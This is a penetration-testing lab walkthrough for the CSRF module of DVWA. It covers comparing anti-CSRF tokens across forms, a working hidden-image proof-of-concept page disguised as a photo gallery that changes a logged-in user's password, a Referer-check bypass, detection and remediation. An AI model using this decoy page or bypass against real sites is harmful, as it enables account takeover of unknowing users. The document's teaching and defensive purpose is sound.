# Lab: DVWA CSRF

Change another user's password from a page you control — and learn to find the flaw the way it is actually found: by noticing that a control the application clearly knows how to implement is missing from one particular form.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. Bind the
> container to 127.0.0.1 — these applications are deliberately vulnerable, and several ship with
> known-weak credentials.

**Module:** Client-Side-Attacks · **Target:** DVWA v1.10 (`vulnerables/web-dvwa`) · **Difficulty:** Beginner · **Time:** ~45 min · **OWASP:** A01:2021

## Objective

Most vulnerabilities are found by observing something bad in a response. This one is found by
observing something **absent** — and absence is hard to see, because nothing draws your eye to it.
The objective is a technique as much as an exploit: compare several state-changing forms *within the
same application*, notice that some carry an anti-CSRF token and one does not, and turn that
inconsistency into a working cross-site request forgery that changes the victim's password without
their knowledge or their current password. You will finish with a repeatable habit — enumerate
state-changing endpoints, tabulate their protections, and investigate every gap in the table.

## Prerequisites

Knowledge:

- Why a browser attaches cookies to requests it did not originate — the ambient-authority problem
  that makes CSRF possible at all. See [[Cross-site-Request-Forgery-(CSRF-XSRF)]].
- The difference between *authentication* (the browser proves who it is) and *intent* (the user
  meant to do this). CSRF exploits applications that check only the first.
- Cookie attributes, particularly `SameSite`, from [[Cookie-Attributes]].

Tooling:

- Docker, `curl`, `python3` (for a one-line static file server), and a browser.
- **Not required:** Burp Suite, which was not installed on the host that produced this transcript.
  Its "Generate CSRF PoC" feature builds the exploit page for you; write it by hand once first.

## Environment Setup

Check the port before binding. On the host that produced this transcript **port 8080 was already
occupied**, so DVWA was bound to **8081**:

```bash
ss -tlnp | grep -E ':(8080|8081)\b' || echo 'both free'
```

```bash
docker run -d --name dvwa -p 127.0.0.1:8081:80 vulnerables/web-dvwa
```

Browse to `http://127.0.0.1:8081/setup.php`, click **Create / Reset Database**, log in at
`/login.php` as `admin` / `password`, and set **DVWA Security** to **Low** on `/security.php`.

```bash
cd /tmp && rm -f dvwa.jar

TOKEN=$(curl -s -c dvwa.jar http://127.0.0.1:8081/login.php \
  | grep -oP "name='user_token' value='\K[0-9a-f]{32}")
curl -s -b dvwa.jar -c dvwa.jar -o /dev/null \
  -d "username=admin&password=password&Login=Login&user_token=${TOKEN}" \
  http://127.0.0.1:8081/login.php

STOKEN=$(curl -s -b dvwa.jar -c dvwa.jar http://127.0.0.1:8081/security.php \
  | grep -oP "name='user_token' value='\K[0-9a-f]{32}")
curl -s -b dvwa.jar -c dvwa.jar -o /dev/null \
  -d "security=low&seclev_submit=Submit&user_token=${STOKEN}" \
  http://127.0.0.1:8081/security.php
```

You also need to be logged into DVWA **in a browser**, since the point of CSRF is that the victim's
browser supplies the session. Log in at `http://127.0.0.1:8081/login.php` and leave the tab open.

Verify the page is reachable:

```bash
curl -s -b dvwa.jar http://127.0.0.1:8081/vulnerabilities/csrf/ | grep -c 'password_new'
```

## Walkthrough

### 1. Inventory the state-changing forms

Before looking at any single form, list them. Three DVWA forms change server-side state while you
are authenticated: **login**, **security level**, and **password change**. That inventory is the
entire method — CSRF is a per-endpoint property, so a per-endpoint table is the only way to see it.

### 2. Compare their anti-CSRF protection

Ask one question of each page: does the rendered form contain a `user_token` field? DVWA emits it
through a single helper, so the field has a fixed, greppable shape:

```php
function tokenField() {  # Return a field for the (CSRF) token
	return "<input type='hidden' name='user_token' value='{$_SESSION[ 'session_token' ]}' />";
}
```

```bash
for p in login.php security.php vulnerabilities/csrf/; do
  n=$(curl -s -b /tmp/dvwa.jar "http://127.0.0.1:8081/$p" | grep -c "name='user_token'")
  printf '%-22s user_token fields: %s\n' "$p" "$n"
done
```

The captured result:

```text
login.php              user_token fields: 1
security.php           user_token fields: 1
vulnerabilities/csrf/  user_token fields: 0
```

**That is the finding.** At Security = Low the password-change form contains no `user_token` field
at all, while the login and security forms both do. This is the negative space worth learning to
see: the application demonstrably knows how to implement anti-CSRF tokens, has a helper for it, and
uses that helper elsewhere — then omits it on the one form that changes a credential.

The contrast is what makes this reportable with confidence. An application with no tokens anywhere
might be relying on a framework defence you have not spotted, on `SameSite`, or on a custom header.
An application that protects two forms and not the third has an **inconsistency**, and an
inconsistent security control is a defect regardless of what else is in place.

DVWA's own source confirms the mechanism. The wrapper page emits the token conditionally:

```php
if( $vulnerabilityFile == 'high.php' || $vulnerabilityFile == 'impossible.php' )
	$page[ 'body' ] .= "			" . tokenField();
```

At Low and Medium the branch is not taken, so no token is rendered and — crucially — none is checked
server-side either. A token that is rendered but never validated is the *other* half of this bug
class, common enough that you should always test both directions; see [[CSRF-Token-Flaws]].

### 3. Read the sink

The **Low** implementation of the password change:

```php
if( isset( $_GET[ 'Change' ] ) ) {
	// Get input
	$pass_new  = $_GET[ 'password_new' ];
	$pass_conf = $_GET[ 'password_conf' ];

	// Do the passwords match?
	if( $pass_new == $pass_conf ) {
		// They do!
		$pass_new = md5( $pass_new );

		// Update the database
		$insert = "UPDATE `users` SET password = '$pass_new' WHERE user = '" . dvwaCurrentUser() . "';";
```

Read the missing pieces, not the present ones:

- **No token check.** Nothing ties this request to a page the application served.
- **No current-password check.** The attacker does not need the victim's existing password — which
  is what turns this from a nuisance into account takeover, and makes re-authentication the single
  most effective control on this form.
- **No `Referer` or `Origin` check** at this level.
- **It is a `GET`.** The form is `<form action="#" method="GET">` and the handler reads `$_GET`. A
  state-changing GET is exploitable by anything that makes a browser fetch a URL — no form, no
  JavaScript, no interaction beyond loading a page.

The account acted upon is `dvwaCurrentUser()`, taken from the session. So whoever's browser sends
the request is whoever gets their password changed. That is CSRF in one sentence.

### 4. Build the exploit page

Because the endpoint accepts GET, the minimal exploit is an image tag:

```html
<!doctype html>
<html>
  <head><title>Holiday photos</title></head>
  <body>
    <h1>Holiday photos</h1>
    <p>Sorry, the gallery is still loading.</p>

    <!-- The victim's browser fetches this URL and attaches their DVWA session cookie. -->
    <img src="http://127.0.0.1:8081/vulnerabilities/csrf/?password_new=pwned123&amp;password_conf=pwned123&amp;Change=Change"
         width="1" height="1" alt="">
  </body>
</html>
```

Serve it from a **different origin** than the target:

```bash
mkdir -p /tmp/csrf-poc && cd /tmp/csrf-poc
# save the HTML above as index.html
python3 -m http.server 8000 --bind 127.0.0.1
```

With the DVWA tab still logged in, visit `http://127.0.0.1:8000/` in the same browser. The browser
loads the "image", attaches the DVWA cookie — cookies are scoped to host and path, not to the page
that triggered the request — and the password changes. The image fails to render, since the response
is HTML, which is exactly why a 1×1 tag plus an excuse about a broken gallery is the classic
delivery. Confirm by logging out and back in with `admin` / `pwned123`.

> [!note] This PoC is deliberately same-site — and that matters
> `127.0.0.1:8000` and `127.0.0.1:8081` differ in **port**, making them different *origins* but the
> **same site**, because `SameSite` is evaluated on host, not port. So this demonstration does
> **not** exercise `SameSite` protection at all, and a reader who concludes "SameSite doesn't stop
> CSRF" from it has learned the wrong lesson. For a genuinely cross-site attacker origin on
> loopback, serve the PoC from a different host — `--bind 127.0.0.2`, or a hostname in `/etc/hosts`
> — and watch the difference in devtools. Verify this yourself rather than trusting the note: cookie
> defaults vary by browser and version, and DVWA's session cookie sets no `SameSite` attribute.

### 5. Defeat the Medium check

Set **DVWA Security** to **Medium**. A check appears — and it is a check on the *wrong thing*:

```php
	// Checks to see where the request came from
	if( stripos( $_SERVER[ 'HTTP_REFERER' ] ,$_SERVER[ 'SERVER_NAME' ]) !== false ) {
```

The request is accepted if the `Referer` header contains the server's name **anywhere**. Two
independent problems:

- **`stripos` is a substring search, not an origin comparison.** A referring page at
  `http://attacker.example/127.0.0.1/` satisfies it, as does any attacker-controlled path or
  subdomain containing the string. Same prefix-versus-meaning mistake as the file inclusion lab's
  `fnmatch("file*", …)`.
- **`Referer` is not a reliable input.** It is absent on many navigations depending on the referrer
  policy in force, so suppressing the header is itself worth testing.

Header-based origin checks *can* be done correctly — the `Origin` header, exact allow-listed
comparison, deny by default when missing. Substring matching on `Referer` is not that. See
[[Referer-based-access-control]] for the same anti-pattern applied to authorisation.

### 6. See the control implemented correctly at High

High finally calls the helper the rest of the application was already using:

```php
if( isset( $_GET[ 'Change' ] ) ) {
	// Check Anti-CSRF token
	checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php' );
```

```php
function checkToken( $user_token, $session_token, $returnURL ) {  # Validate the given (CSRF) token
	if( $user_token !== $session_token || !isset( $session_token ) ) {
		dvwaMessagePush( 'CSRF token is incorrect' );
		dvwaRedirect( $returnURL );
	}
}
```

An attacker's page cannot read the token, because reading it means reading a cross-origin response —
precisely what the same-origin policy forbids. Note the comparison is `!==`, strict on value and
type, and the token is regenerated by `generateSessionToken()` on each render.

Two caveats for real assessments. **An XSS bug on the same origin defeats any CSRF token**, because
injected script reads the token out of the DOM before submitting — which is how
[[Lab-DVWA-Reflected-XSS]] and this lab chain together. And the `impossible` level adds
`password_current`: re-authentication is the control that still holds when the token is compromised.

## Expected Result

> [!success] Proof of exploitation
> Two artefacts. **The finding:** a request for `/vulnerabilities/csrf/` at Security = Low returns a
> password-change form containing **zero** `user_token` fields, while `/login.php` and
> `/security.php` each return **one** — the same application, the same helper function, applied
> inconsistently. **The exploit:** loading an attacker-hosted page containing only an `<img>` tag
> pointed at `/vulnerabilities/csrf/?password_new=…&password_conf=…&Change=Change` changes the
> logged-in user's password, with no interaction beyond viewing the page and without the attacker
> knowing the current password. Logging in with the new value confirms it.

## Detection

CSRF is hard to detect after the fact, because every individual request is well-formed and carries a
valid session. The signals are contextual, not syntactic:

| Source | Signal |
| --- | --- |
| Access log — `Referer` | The strongest available signal. A state-changing request whose `Referer` is an external origin, or absent when your application always sets one, is the anomaly. Log the header; many default formats omit it. |
| Access log — method | A state-changing action arriving as **GET** is both the vulnerability and the detection opportunity. Alert on any GET to an endpoint that mutates data; there should be none. |
| Application audit log | A password change with no preceding `GET` of the password-change page from the same session. Users load a form before submitting it; forged requests do not. |
| Support tickets | Realistically the first detection for CSRF is a user reporting they were locked out. Treat "I can't log in and I didn't change my password" as a security signal, not a helpdesk one. |

What a defender would **not** see: nothing in the request body or query string is malformed, so WAF
signatures have nothing to match. This is a design flaw, and detection engineering cannot
substitute for the fix.

## Remediation

1. **Synchroniser tokens on every state-changing request**, generated per session or per request,
   compared with a constant-time equality check, validated server-side with no exceptions. The bug
   here is not that DVWA lacks the mechanism — it is that the mechanism was applied inconsistently.
   Enforce it centrally, in middleware, so protection is the default and an unprotected endpoint has
   to be explicitly and visibly opted out.
2. **Never mutate state on GET.** Restrict side effects to POST/PUT/PATCH/DELETE. This alone kills
   the `<img>` delivery in step 4 and is a one-line change in most routers.
3. **Set `SameSite` on session cookies** — `Lax` at minimum — together with `Secure` and `HttpOnly`.
   Defence in depth, not a replacement for tokens: see [[SameSite-Cookie-Bypass]] for its limits.
4. **Re-authenticate for sensitive actions.** Requiring `password_current` on a password change, and
   step-up authentication on payment or email changes, means a forged request fails even when every
   other control is bypassed. DVWA's `impossible` level does exactly this.
5. **Validate `Origin` correctly where you use it** — exact match against an allow-list, reject when
   absent. Never `stripos` against a substring.
6. **Fix XSS first.** Same-origin script execution defeats every token-based CSRF defence, so a CSRF
   control is only as strong as the origin's XSS posture.

## Cleanup

```bash
docker rm -f dvwa
rm -f /tmp/dvwa.jar
rm -rf /tmp/csrf-poc
```

Stop the PoC server with Ctrl-C, then confirm nothing is still listening:

```bash
ss -tlnp | grep -E ':8000\b' || echo 'poc server stopped'
```

Clear cookies for `127.0.0.1` in the browser you used — a live DVWA session on loopback is reachable
from every other page you open on localhost, the very property this lab exploited.

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `docker: Bind for 127.0.0.1:8080 failed: port is already allocated` | Another service holds 8080 | Bind 8081 as shown; run the `ss -tlnp` check first |
| The token-count loop prints `0` for all three pages | The cookie jar is not authenticated, so every page is the login redirect | Re-run the setup block, then the loop |
| `vulnerabilities/csrf/` shows a `user_token` | Security level is High or Impossible | Reset to Low at `/security.php` |
| Password does not change when visiting the PoC | The browser is not logged into DVWA, or an extension blocked the request | Confirm the DVWA tab is logged in; check the network panel |
| PoC works but you expected `SameSite` to block it | Both are `127.0.0.1`, so same site — ports do not define a site | Re-serve with `--bind 127.0.0.2` for a cross-site origin |
| Medium level rejects the request | No `Referer`, or one lacking the server name | Craft a page whose URL contains the string, or test the header-absent path |
| Locked out after the exploit | The password really did change | Log in with the value you set, or reset via `/setup.php` |

## References

- [DVWA — digininja/DVWA](https://github.com/digininja/DVWA) — upstream project and the per-level source quoted above.
- [OWASP Cross-Site Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html) — the token, `SameSite` and re-authentication guidance used in remediation.
- [OWASP Web Security Testing Guide — Testing for Cross Site Request Forgery](https://owasp.org/www-project-web-security-testing-guide/) — the methodology this walkthrough follows.
- [CWE-352: Cross-Site Request Forgery (CSRF)](https://cwe.mitre.org/data/definitions/352.html) — the weakness class.
- [MDN — Set-Cookie SameSite attribute](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie/SameSite) and [Referer](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Referer) — the definition of "site" behind the step-4 note, and why the Medium level's input is unreliable.

## Related

- [[Cross-site-Request-Forgery-(CSRF-XSRF)]] — the technique note this lab puts into practice.
- [[CSRF-Token-Flaws]] — tokens that exist but are not validated, reused, or predictable; the other half of this bug class.
- [[SameSite-Cookie-Bypass]] — the limits of the cookie attribute recommended in remediation.
- [[CSRF-in-JSON-and-CORS-Contexts]] — how the attack adapts when the endpoint expects JSON rather than a form.
- [[Cookie-Attributes]] — `SameSite`, `Secure` and `HttpOnly`, and what each actually prevents.
- [[Referer-based-access-control]] — the same substring-matching anti-pattern applied to authorisation.
- [[Clickjacking]] — the other attack that abuses a victim's authenticated session from a page you control.
- [[Lab-DVWA-Reflected-XSS]] — the bug that defeats every CSRF token on the same origin.
- [[Lab-DVWA-SQL-Injection]] — where the MD5 hash this form writes ends up, and why it is crackable.
